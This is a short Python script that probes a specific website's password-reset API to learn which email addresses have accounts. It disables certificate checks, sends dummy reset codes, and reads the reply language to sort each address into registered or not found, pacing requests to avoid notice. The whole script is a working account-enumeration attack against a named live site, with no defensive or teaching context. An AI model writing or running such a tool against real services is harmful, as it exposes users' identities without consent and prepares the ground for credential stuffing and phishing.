import json,ssl,urllib.request,urllib.error,time,sys
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
B='https://cannjudge.cn'
def post(body):
    d=json.dumps(body).encode()
    r=urllib.request.Request(B+'/api/users/password/reset',data=d,headers={'Content-Type':'application/json','User-Agent':'Mozilla/5.0'})
    try:
        with urllib.request.urlopen(r,timeout=15,context=ctx) as resp: return resp.status,resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return 0,str(e)
def probe(em):
    st,b=post({'email':em,'code':'000000','newPassword':'REDACTED_TEST_PW'})
    # 英文=已注册；中文=不存在
    reg = 'verification code incorrect' in b or 'verification code expired' in b or 'too many' in b
    return reg, st, b[:70]
cands=sys.argv[1:]
for em in cands:
    reg,st,b=probe(em)
    print(f"{'REGISTERED' if reg else 'not-found '}  {em:38s} {st} {b}")
    time.sleep(0.35)
